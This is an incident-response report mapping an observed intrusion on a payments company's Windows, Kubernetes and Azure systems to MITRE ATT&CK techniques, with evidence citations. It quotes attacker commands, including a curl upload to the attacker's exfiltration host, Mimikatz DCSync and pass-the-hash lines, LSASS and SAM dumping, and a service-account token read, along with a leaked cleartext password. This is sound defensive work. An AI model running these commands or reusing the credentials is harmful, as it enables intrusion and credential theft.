# MITRE ATT&CK Mapping — AIR-DS-2026-001

Mapped **only** from observed evidence. Each row cites the stream/evidence artefact. Tactics are ordered by the attack's progression. Rows marked **[MDE]** are corroborated by Microsoft Defender for Endpoint detection names (`evidence/mde_highlights.txt`); rows citing `runcommand_*` come from the recovered RunCommand script bodies (F12).

> **v1.1 reconciliation addendum.** The mapping below is the v1.0 set and is **preserved
> unchanged**. v1.1 additions (see `IR_Report.md` §8 and Appendix F): **T1003.006** DCSync — remote failed,
> **local SYSTEM on dc01 succeeded**; **T1556** extended to AAD Connect Provisioning Agent control + a new
> Entra app credential (DF-53, C-33); **T1021.001** interactive RDP side-session ws01→fs01 (DF-56).

## Initial Access
| Technique | ID | Evidence |
|---|---|---|
| Exploit Public-Facing Application | T1190 | SQLi in `Track.aspx?ref=` (AppGW/`logs-mizanpay.api`); PostgreSQL `COPY … FROM PROGRAM` RCE (`logs-auditd.log`, `evidence/lnx01_k8s_pivot.txt`); KYC upload `.jpg`/`.ASHX` extension-filter bypass (`logs-mizanpay.upload`) |
| Valid Accounts | T1078 / T1078.004 | `svc_settle`, `adm.r.cruz`, `helpdesk.temp`, `svc_deploy`; `MizanPay-Deploy` SP (`logs-azure.signinlogs`) |

## Execution
| Technique | ID | Evidence |
|---|---|---|
| Command and Scripting Interpreter: PowerShell | T1059.001 | RunCommand `scriptNN.ps1` as SYSTEM (`evidence/ps_attacker_scripts.jsonl`) |
| Command and Scripting Interpreter: Unix Shell | T1059.004 | `sh /tmp/pl.sh`, `bash -c` on lnx01 (`logs-auditd.log`) |
| Command and Scripting Interpreter: Windows Command Shell | T1059.003 | web-shell `cmd /c`, `pth.bat` (`evidence/sysmon_attacker_procs.jsonl`) |
| Cloud Administration Command | T1651 | **Azure VM Run Command** — 1,646 `runCommand` operations (1,644 `RUNCOMMAND/ACTION` + 2 `RUNCOMMAND/WRITE`) by `MizanPay-Deploy` SP (`logs-azure.activitylogs`); **690 recovered `scriptNN.ps1` bodies (`evidence/runcommand_scripts.jsonl`, F12) [MDE: *Azure RunScript used to deploy malicious code*]** |
| Container Administration Command | T1609 | Kubelet `/run/...?cmd=` exec into pods (`logs-auditd.log`) |
| Scheduled Task/Job | T1053.005 | ws01 `\IT\Patch Saturday reminder`, `\IT\Disk space report`, `\IT\GPO report` (**resolved benign — `r.cruz` automation**, F6) (`evidence/security_4697_4698_services.jsonl`) |

## Persistence / Privilege Escalation
| Technique | ID | Evidence |
|---|---|---|
| Account Manipulation: Additional Cloud Roles | T1098.003 | `Helpdesk Temp` and `Renzon Cruz (admin)` added to **Global Administrator** outside PIM (`logs-azure.auditlogs`) |
| Account Manipulation: Additional Cloud Credentials | T1098.001 | Credential `pentest-i251` added to `SIM-Vendor Cloud Backup Connector` app (`logs-azure.auditlogs`) |
| Create Account: Cloud Account | T1136.003 | `pentest-i200-test` application + service principal created by `helpdesk.temp` (`logs-azure.auditlogs`) |
| Steal or Forge Authentication Certificates | T1649 | ADCS **ESC1** (`MizanVPNUser`) cert for `CN=adm.r.cruz` / `CN=Renzon Cruz (admin)`, then PKINIT TGT (`evidence/security_adcs_4886_4887_4888.jsonl`, `evidence/security_kerberos_pkinit.jsonl`) |
| Valid Accounts: Domain Accounts | T1078.002 | `adm.r.cruz` PKINIT/pass-the-ticket, DCSync as SYSTEM (`evidence/security_4648_explicit.jsonl`) |
| Exploitation for Privilege Escalation | T1068 | PostgreSQL `COPY FROM PROGRAM` → `postgres` on lnx01 (`logs-auditd.log`); **GodPotato (`gp.exe`) / JuicyPotato (`jp.exe`) / EfsPotato / SpoofPrnt (`ps.exe`) on web01 [MDE]** (`evidence/mde_highlights.txt`, F13) |
| Deploy Container | T1610 | Pod `pentest-hijack-check` created in `payments` (`logs-k8s.audit`) |

## Defense Evasion
| Technique | ID | Evidence |
|---|---|---|
| Impair Defenses: Disable or Modify Tools | T1562.001 | `Add-MpPreference -ExclusionPath 'C:\Temp'` / `-ExclusionProcess mk*.exe` (ws02 `script58/62/67`, `evidence/ps_attacker_scripts.jsonl`); **ws03 `mk.exe` → [MDE: *Defender detection bypass*]** |
| Masquerading | T1036 | Tools renamed `mk.exe`→`mk2.exe`→`mkx.exe`/`mk_cp0.exe`; IT-task names on ws01 (`evidence/ps_attacker_scripts.jsonl`) |
| Indicator Removal | T1070 | Pod `pentest-hijack-check` repeatedly created/deleted (`logs-k8s.audit`) |
| Modify Authentication Process | T1556 | ADCS template abuse + PKINIT certificate logon (`evidence/security_adcs_4886_4887_4888.jsonl`) |
| Obfuscated Files or Information | T1027 | base64-encoded `pth.bat` (`script14`), `mk2/mkx` and C# `MiniDumpWriteDump` recompiles to evade AV (`evidence/runcommand_decoded_payloads.txt`, `script84–91`) |

## Credential Access
| Technique | ID | Evidence |
|---|---|---|
| OS Credential Dumping: LSASS Memory | T1003.001 | `comsvcs.dll MiniDump` lsass on dc01/web01/ws02 (`evidence/sysmon_attacker_procs.jsonl`) |
| OS Credential Dumping: SAM / LSA Secrets / NTDS | T1003.002/.004/.003 | `reg save hklm\{sam,security,system}`; `ntdsutil ifm create full`; `esentutl /vss SAM` (`evidence/ps_attacker_scripts.jsonl`) |
| OS Credential Dumping: DCSync | T1003.006 | 4662 replication (svc_settle/WEB01$/dc01$); `lsadump::dcsync /user:krbtgt` (`evidence/security_4662_replication.jsonl`) |
| Unsecured Credentials: Credentials In Files | T1552.001 | `findstr "MizanPay-Deploy" C:\inetpub\*.config …`; kubeconfig `cat`; **`helpdesk.temp` password `Spring2026#` stored cleartext in AD `Description` (F11)** (`logs-system.security`, `logs-auditd.log`, `evidence/helpdesk_temp_origin.txt`) |
| Unsecured Credentials: Container API | T1552.007 | kubelet `/run` exec; `cat /var/run/secrets/kubernetes.io/serviceaccount/token` (`logs-auditd.log`) |
| Unsecured Credentials: Private Keys | T1552.004 | `settlement-ad` key read via `cat /keys/*`; PFX `ad4.pfx` (`logs-auditd.log`) |
| Steal Application Access Token | T1528 | Deployment kubeconfig `deployer-token`; SP secret; IMDS token (`logs-k8s.audit`, `evidence/ps_attacker_scripts.jsonl`) |
| Kerberoasting / AS-REP Roasting | T1558.003/.004 | `Rubeus kerberoast/asreproast` (`evidence/sysmon_attacker_procs.jsonl`) |
| Credentials from Web Browsers | T1555.003 | Edge `Login Data`/`Cookies`/`Web Data` copied from ws02/ws03/ws05–07 → uploaded via `put.ASHX` (`script33–46`, F14) **[MDE: *Possible theft of passwords and other sensitive web browser information*]** |
| Credentials from Password Stores | T1555.004 | `AppData\{Local,Roaming}\Microsoft\Credentials`, `Vault`, DPAPI `Microsoft\Protect\<SID>` master keys copied (F14) |
| Steal Web Session Cookie | T1539 | Edge `Cookies` exfiltrated (F14) |
| OS Credential Dumping: Cached Domain Credentials | T1003.005 | `mk.exe lsadump::cache` on ws02 (`evidence/ps_attacker_scripts.jsonl`) |
| OS Credential Dumping: Security Account Manager | T1003.002 | `esentutl /y /vss …\config\SAM` (ws02) **[MDE: *Credential Dumping Via Esentutl*]** |

## Discovery
| Technique | ID | Evidence |
|---|---|---|
| Account Discovery: Domain Account | T1087.002 | `/tmp/ld.py` queries (`logs-auditd.log`) |
| Permission Groups Discovery: Domain Groups | T1069.002 | `ld.py` group queries (Domain Admins, Enterprise Admins, …) |
| File and Directory Discovery | T1083 | `find /opt/mizan-deploy`, `findstr`, `ls -la /keys` (`logs-auditd.log`) |
| Remote System Discovery | T1018 | `getent hosts`, `nc -z` to dc01/k8s nodes (`logs-auditd.log`) |
| Active Scanning | T1595 | 84,668 `/admin/Default.aspx` requests; kubelet `10250` port scan; `/dev/tcp` checks (`logs-azure.application_gateway`, `logs-auditd.log`) |
| Container and Resource Discovery | T1613 | `kubectl get ns/pods/nodes -o wide`, `auth can-i --list` (`logs-k8s.audit`) |
| Cloud Service Discovery | T1526 | Entra app enumeration via `script38/39` on fs01 (`evidence/ps_attacker_scripts.jsonl`) |
| System Owner/User Discovery | T1033 | `whoami`, `whoami /groups` (`evidence/sysmon_attacker_procs.jsonl`) |

## Lateral Movement
| Technique | ID | Evidence |
|---|---|---|
| Remote Services: SMB/Windows Admin Shares | T1021.002 | `net use \\web01\C$`, `net use R: \\10.10.1.10\artx`, `sc \\dc01 query` (`evidence/sysmon_attacker_procs.jsonl`, `evidence/security_4648_explicit.jsonl`) |
| Use Alternate Authentication Material: Pass the Hash | T1550.002 | `sekurlsa::pth /user:adm.r.cruz /ntlm:05ad5572…` (`evidence/ps_attacker_scripts.jsonl`) |
| Use Alternate Authentication Material: Pass the Ticket | T1550.003 | `Rubeus ptt /ticket:adm.kirbi` on ca01 (`evidence/sysmon_attacker_procs.jsonl`) |
| Remote Services (LDAP/WinRM/WMI) | T1021 | `ld.py` binds to dc01:636; WinRM/WMI streams; `Invoke-Command` (`logs-auditd.log`, `logs-mizan_windows.winrm`) |

## Collection
| Technique | ID | Evidence |
|---|---|---|
| Data from Local System | T1005 | NTDS.dit/IFM, SAM/SECURITY/SYSTEM, `lsass.dmp` (`logs-iis.access`, `evidence/ps_attacker_scripts.jsonl`) |
| Data from Information Repositories | T1213 | k8s payment secrets; LDAP directory dump `/tmp/artx_all.txt` (`logs-k8s.audit`, `logs-auditd.log`) |
| Automated Collection | T1119 | `base64 -w0 sec/*.txt` loop over all secrets on lnx01 (`logs-auditd.log` L217558) |
| Data Staged: Local Data Staging | T1074.001 | `sec/*.b64`, `C:\Temp\artx`, `C:\Temp\loot\ws02`, `C:\CorpData`, `C:\Temp\artex_stage` (`logs-auditd.log`, `evidence/runcommand_decoded_payloads.txt`) |
| Archive Collected Data | T1560 | `Compress-Archive` of `kyc`/`exports` + `C:\CorpData\*` + `mizanpay-config-backup-20251205.zip` into `C:\Temp\artex_stage` (`script95/99`, F12) |
| Data from Information Repositories | T1213.002 | **SharePoint/M365 enumeration + CEO mailbox hunt** via Graph token (`script49–65`) |

## Command and Control
| Technique | ID | Evidence |
|---|---|---|
| Application Layer Protocol: Web Protocols | T1071.001 | HTTPS to `artex.agenticir.si` (37.27.52.19) from lnx01/k8s02/web01 (`logs-mizan_egress.proxy`); **`curl POST https://artex.agenticir.si/api/workspace/upload?path=tasks/13/i172/exfil` (`script3`, F12)** |
| Ingress Tool Transfer | T1105 | `curl -o C:\artx\pp.jpg http://10.10.1.20/...`; download of `mk*.exe`, `Rubeus.exe`, `Certify.exe` from `…/uploads/kyc/CUS-777777/` (`evidence/runcommand_decoded_payloads.txt`, `logs-mizanpay.upload`) |
| Non-Application Layer Protocol | T1095 | Kubelet API `10250` exec channel (`logs-auditd.log`) |
| Web Service | T1102 | Web shell (`f/put/sh.ASHX`) as the C2/command channel (`logs-iis.access`, F1) |

## Exfiltration
| Technique | ID | Evidence |
|---|---|---|
| Exfiltration Over C2 Channel | T1041 | Domain DB/secret collection to `artex.agenticir.si`; **~179 MiB served to the attacker at the AppGW/IIS edge**; NTDS.dit 100 MB download via `f.ASHX` (`logs-iis.access`, `logs-mizan_egress.proxy`, `evidence/appgw_bytes.txt`) |
| Exfiltration Over Web Service | T1567 | Egress of staged k8s secrets (`logs-auditd.log`, `logs-mizan_egress.proxy`); **`curl POST …/api/workspace/upload?path=tasks/13/i172/exfil` (`script3`)**; browser/DPAPI loot via `put.ASHX` (F14) |

## Impact / other
| Technique | ID | Evidence |
|---|---|---|
| Data Manipulation: Stored Data Manipulation | T1565.001 | SQLi `DELETE FROM artex_out` (`logs-mizanpay.api`) |
| Account Access Removal | — | *Not observed* (no 4720/4728/4732/4756; no 1102) |

## Tooling observed (offensive binaries / scripts)
| Tool | Purpose | Evidence / [MDE] name |
|---|---|---|
| `Certify.exe` | ADCS ESC1/`find --vulnerable` | `script21/23`, `script36`; **[MDE: *Ravartar*, *Suspicious ADCS hack tool*]** |
| `Rubeus.exe` | `asktgt`/`asktgs`/`kerberoast`/`ptt` | `script22/24/25/31`; **[MDE: *Kekeo*, *Rubeus kerberoasting tool*]** |
| `mk.exe` / `mk2.exe` / `mkx.exe` | Mimikatz `sekurlsa`/`lsadump`/`dcsync` (renamed for AV evasion) | `script58–91`; **[MDE: *Mimikatz credential theft tool*]** |
| `gp.exe`, `jp.exe`, `ps.exe`, EfsPotato | Potato privilege escalation | web01; **[MDE: *GodPotato/JuicyPotato/EfsPotato/SpoofPrnt*]** |
| `comsvcs.dll MiniDump`, `esentutl /vss`, `ntdsutil ifm` | LSASS/SAM/NTDS dumping | `script19`, ws02 `esentutl`; **[MDE: *Credential Dumping Via Esentutl*, *Suspicious credential dump from NTDS.dit*]** |
| `f.ASHX`/`put.ASHX`/`sh.ASHX`/`srv.ASHX` | Web-shell command channel / upload / download | `logs-iis.access`; **[MDE: *Possible web shell file and post-exploitation activity*]** |
| `/tmp/ld.py`, `/tmp/{pl,ic,pc,w,e,f,u,cp,hs}.sh`, `/tmp/l2.py` | LDAP dump, k8s recon, loader chain on lnx01 | `logs-auditd.log`; **[MDE: *Suspicious process executed by a network service*]** |

## Host-triage corroboration (Phase 9 — on-disk)

The endpoint triage (`Forensics Triage/extracted/`) independently confirms the mapped techniques and adds hashes, file-creation times, and host-level event records (`findings.md` F15–F20).

| Technique | ID | Host-triage evidence |
|---|---|---|
| Command and Scripting Interpreter: PowerShell | T1059.001 | Prefetch last-run + Amcache execution of the tools per host (`evidence/prefetch_tools.txt`, `evidence/windows_amcache.txt`) |
| Steal or Forge Authentication Certificates | T1649 | ca01 `Security.evtx` `4886/4887` ×4 (`MIZAN\svc_settle`, `MizanVPNUser`, `Process: Certify.exe`, serials `…0009–000c`) + `4898` template with **`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`**, Domain Users can Enroll (`evidence/ca01_cert_events.txt`) |
| OS Credential Dumping: NTDS | T1003.003 | dc01 `C:\Temp\artx\` (84 files) + `NTDSUTIL` Prefetch 20:25:02, matching the 100 MB `ntds.dit` exfil (`evidence/windows_attacker_paths.txt`) |
| OS Credential Dumping: DCSync | T1003.006 | ca01 `Security.evtx` 4688: `mk.exe privilege::debug "lsadump::dcsync … /user:krbtgt /authticket:C:\Temp\adm.kirbi"` @ 21:09:11 (`evidence/ca01_host_process_events.txt`; F20) |
| Use Alternate Authentication Material: Pass the Ticket | T1550.003 | ca01 `Security.evtx` 4688: `Rubeus.exe ptt /ticket:C:\Temp\adm.kirbi` + `asktgs /service:cifs/dc01… /enctype:aes256 /ptt`; `net use \\dc01\SYSVOL` with cleartext `svc_settle` (`evidence/ca01_host_process_events.txt`; F20) |
| Steal or Forge Kerberos Tickets (PKINIT) | T1558 | ca01 `C:\Temp\adm.kirbi` created 21:09:10 after ESC1/PKINIT; `mk.exe … /authticket:C:\Temp\adm.kirbi` (`evidence/windows_attacker_paths.txt`, `evidence/ca01_host_process_events.txt`) |
| Impair Defenses: Disable or Modify Tools | T1562.001 | dc01 Defender `MPLog`: `mk.exe` = **`HackTool:Win32/Mimikatz!pz`**, ASR `Action: AUDIT`, `Threat:0,0,0` — detected, not blocked (`evidence/dc01_defender_mplog.txt`) |
| Indicator Removal | T1070 | dc01 `C:\Windows\Temp\artex_esc1_marker{,2}.txt` operator markers (`evidence/windows_attacker_paths.txt`) |
| Data Staged: Local Data Staging | T1074.001 | MFT/USN per-host staging: web01 `CUS-777777\`(4,983) + `artex_stage\` + `treasury\Settlements\`; fs01 `i267\`(1,517) + `CorpData\Treasury\Settlements\`; ws02 `loot\`(33,044); ws01/03–07 `push{,2}\` (`evidence/windows_attacker_paths.txt`) |
| Remote Services: Windows Remote Management | T1021.006 | dc01 Amcache `wsmprovhost.exe` 2026-12-07T00:00:19 + Prefetch `WSMPROVHOST` 00:01:03 (`evidence/windows_amcache.txt`) |
| Persistence (absence) | — | **No attacker services, scheduled tasks, Run keys, or network listeners on any of the 11 hosts** (`evidence/windows_registry_persistence.txt`, `evidence/windows_kape_results.txt`) |
| Ingress Tool Transfer | T1105 | `mk.exe` sha1 `e3b6ea8c46fa831cec6f235a5cf48b38a4ae8d69` / sha2 `61c0810a…` on **both** web01 (Amcache) and dc01 (`C:\Temp\mk.exe`); Rubeus sha2 `aaeb69f9…`, Certify sha2 `19f8744d…` (`evidence/windows_amcache.txt`, `evidence/dc01_defender_mplog.txt`) |
| Implant Internal Image | T1525 | **Kubernetes registry image poisoning** — 3 tampered `PUT /v2/mizan/settlement-engine/manifests/1.4.0` pushes (23:34/23:36/23:38) injecting `hj/app/settle.py` (steals `/keys/*`, env, SA token); `HIJACK-MARKER-v2` re-executes hourly (`evidence/lnx01_attacker_workspace.txt`, `evidence/k8s_egress_triage.txt`; F22) |
| Supply Chain Compromise: Software Supply Chain | T1195.002 | Same as T1525 — poisoning of the production payments image `registry.corp.mizanchain.com:30500/mizan/settlement-engine:1.4.0` (`evidence/lnx01_attacker_workspace.txt`; F22) |

## Cloud (Azure / Entra / M365) corroboration (Phase 10 — `Azure Logs/`)

The Azure Logs corpus independently corroborates every mapped cloud technique and adds control-plane, Entra and Defender-XDR provenance (`findings.md` F23–F28).

| Technique | ID | Azure Logs evidence |
|---|---|---|
| Exploit Public-Facing Application | T1190 | WAF `112,185` rule hits from `37.27.52.19` (`SQLI.conf`/`RCE.conf`); SQLi `UPDATE admin_users SET role='admin'`; upload filter bypass via casing/`.jpg`-wrapping (`law-mizan-soc/AGWFirewallLogs.jsonl` L1136/1145/1147; `MizanUpload_CL.jsonl`; F23) |
| Server Software Component: Web Shell | T1505.003 | KYC uploads of `x/y/r/g/s/e/sh/put/srv/srv2/f.ASHX` w/ SHA-256 (`MizanUpload_CL.jsonl`; `DeviceFileEvents`; F23/F27) |
| Cloud Administration Command | T1651 | **1,644 `runCommand/action`** (+ 2 `runCommand/write` = 1,646 family) by SP `MizanPay-Deploy` (`782c556c`) — caller IPs `37.27.52.19` (1,631) / `135.116.68.125` (13); RUNCOMMAND extension state later **deleted/empty** (`AzureActivity.jsonl` L425; `activity-log/*.json`; `azure-state/vm-run-commands.json`; F24) |
| Valid Accounts: Cloud Accounts | T1078.004 | `helpdesk.temp` (plaintext AD `Description` pwd) succeeded from `37.27.52.19`; `adm.r.cruz` used for Entra escalation (`entra-mizan/signIns-*`; `defender-xdr/hunting/EntraIdSignInEvents.jsonl` L10411; F25) |
| Brute Force: Password Spraying / Credentials | T1110.003 / .004 | spray from `37.27.52.19` (`curl/7.88.1`, `Python-urllib/3.12`): `e.costa` 99×`50126` → **`50053` (locked)**; `adm.r.cruz`/`cloudadmin`/`helpdesk.temp`/`r.cruz` (F25) |
| Account Discovery / Domain Account | T1087.002 / T1087.004 | Defender `IdentityQueryEvents`: `svc_settle`/`adm.r.cruz` LDAP `AllObjects/AllComputers/AllAccounts/AllGroups/AllUsers` vs dc01; Graph `/users/delta()`, `/directoryRoles`+members (F25/F27) |
| Cloud Service Discovery | T1526 | Graph recon from C2: 4,377 `GET /servicePrincipals`, `/applications`, `roleManagement/directory/estimateAccess`, `appRoleAssignedTo`, `oauth2PermissionGrants` (`GraphAPIAuditEvents.jsonl`; F25) |
| Account Manipulation: Additional Cloud Credentials | T1098.001 | Key Vault `SecretGet` of `mizanpay-deploy-client`, `mizanpay-backups-sas`, `app-mizanpay-db` (`AzureDiagnostics.jsonl` L97803/97834/127303-127305; F26); `addPass` to `SIM-Vendor`/`pentest-i200-test` (F25) |
| Account Manipulation: Additional Cloud Roles | T1098.003 | `Add member to role outside of PIM` → **Global Administrator** for `Helpdesk Temp` + `Renzon Cruz (admin)` (`directoryAudits.jsonl` L392/418/765; `roleAssignments.jsonl`; F25) |
| Create Account: Cloud Account | T1136.003 | backdoor app+SP **`pentest-i200-test`** created by `helpdesk.temp` 20:59:48 (`directoryAudits.jsonl` L511-513; `GraphAPIAuditEvents` L39425; F25) |
| Unsecured Credentials: Private Keys / Credentials In Files | T1552.004 / T1552.001 | Key Vault secret reads; cleartext creds in on-host command lines (fs01/ca01) and AD `Description` (`AzureDiagnostics.jsonl`; F21/F26) |
| Data from Cloud Storage Object | T1530 | C2 pulls **six backup blobs** from `stmizanbackups` `nightly/` via SAS (`StorageBlobLogs.jsonl` L159257-159262; F26) |
| Exfiltration to Cloud Storage | T1567.002 | the same SAS-based `GetBlob` pull to attacker control (`AzureDiagnostics.jsonl`/`StorageBlobLogs.jsonl`; F26) |
| Application Layer Protocol / Web Protocols | T1071.001 | C2 egress: `lnx01`/`web01`/`k8s02` → `artex.agenticir.si`=`37.27.52.19` (Defender `DeviceNetworkEvents` L25897+; F27) |
| Email Collection (absence) | T1114 | **No mailbox forwarding / inbox rule** (`m365-exchange/mailboxes.json` all `ForwardingSmtpAddress=null`; F26) |
